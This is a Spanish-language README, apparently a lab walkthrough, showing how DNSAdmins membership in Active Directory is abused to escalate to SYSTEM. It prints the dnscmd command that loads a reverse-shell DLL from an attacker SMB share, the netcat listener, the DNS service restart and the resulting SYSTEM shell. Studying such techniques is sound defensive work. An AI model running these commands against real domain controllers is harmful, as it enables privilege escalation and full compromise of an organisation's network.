## ¿Qué es LOTL? 
Living off the Land es una técnica que consiste en aprovechar herramientas y funcionalidades legítimas del propio sistema operativo para ejecutar acciones ofensivas sin depender de herramientas externas.

En este repositorio demostraré cómo el abuso de privilegios DNSAdmins en Active Directory puede permitir la modificación de la configuración del servicio DNS y facilitar técnicas como DLL Hijacking.

## ¿Qué necesita un atacante para lograrlo?

Esta técnica pertenece a la fase de post-explotación, por lo que el atacante debe haber obtenido previamente acceso a la infraestructura y contar con credenciales de un usuario que pertenezca al grupo DNSAdmins en Active Directory (pero solo con el acceso, se pueden hacer muchas cosas) :) .

## Enumeración y Descubrimiento del Permiso 
Una vez obtenido acceso a la infraestructura, nos toca enumerar, para darnos cuenta de que alcance tenemos y hasta donde podemos vulnerar la infraestructura. 

Enumerar la lista de grupos, incluyendo grupos locales:

```cmd
net localgroup , net group
```
Aqui estaremos viendo los grupos de dominio y los grupos locales a los que el usuario forma parte. 

```cmd
DnsAdmins
```
## Ejecución 

Luego de completar el proceso de enumeración, crearé una DLL utilizando ```MSFvenom```, configurada para establecer una conexión reversa hacia mi máquina atacante. La intención es aprovechar que el servicio DNS se ejecuta bajo la cuenta ```NT AUTHORITY\SYSTEM``` de modo que al cargar la DLL, la ejecución herede los privilegios de dicha cuenta.

Previamente, en otra terminal ya habre iniciado mi listener: 

```cmd
sudo nc -nlvp 4444 (escojo este puerto porque fue en el cual configure mi dll) 

```
### Dentro de Windows 

```
*Evil-WinRM* PS C:\Users\joseph\Documents> dnscmd.exe /config /serverlevelplugindll \\10.10.16.42\share\pwned.dll 

Registry property serverlevelplugindll successfully reset.
Command completed successfully.

*Evil-WinRM* PS C:\Users\joseph\Documents> sc.exe stop dns

SERVICE_NAME: dns
        TYPE               : 10  WIN32_OWN_PROCESS
        STATE              : 3  STOP_PENDING
                                (STOPPABLE, PAUSABLE, ACCEPTS_SHUTDOWN)
        WIN32_EXIT_CODE    : 0  (0x0)
        SERVICE_EXIT_CODE  : 0  (0x0)
        CHECKPOINT         : 0x0
        WAIT_HINT          : 0x0
*Evil-WinRM* PS C:\Users\joseph\Documents> sc.exe start dns 

SERVICE_NAME: dns
        TYPE               : 10  WIN32_OWN_PROCESS
        STATE              : 2  START_PENDING
                                (NOT_STOPPABLE, NOT_PAUSABLE, IGNORES_SHUTDOWN)
        WIN32_EXIT_CODE    : 0  (0x0)
        SERVICE_EXIT_CODE  : 0  (0x0)
        CHECKPOINT         : 0x0
        WAIT_HINT          : 0x7d0
        PID                : 356
        FLAGS              :
*Evil-WinRM* PS C:\Users\joseph\Documents> 
```
Lo que hice fue cargar mi dll aprovechando la tecnica living of the land, reiniciar el servicio utilizando un recurso propio del sistema "sc.exe" stop and start, ya al reiniciar el sistema mi dll se cargo dentro de la memoria sin tocar el disco por lo cual no fue detectada por ningun antivirus, esto me permitio adquirir ejecucion remota de codigo con los permisos mas elevados del sistema en mi terminal en donde tengo el listener

```
┌──(joseph㉿archlinux)-[~/Desktop]
└─$ sudo nc -nlvp 4444         
listening on [any] 4444 ...
connect to [10.10.16.42] from (UNKNOWN) [10.129.96.155] 50633
Microsoft Windows [Version 10.0.14393]
(c) 2016 Microsoft Corporation. All rights reserved.
```
```
C:\Windows\system32>whoami 
whoami
nt authority\system
```

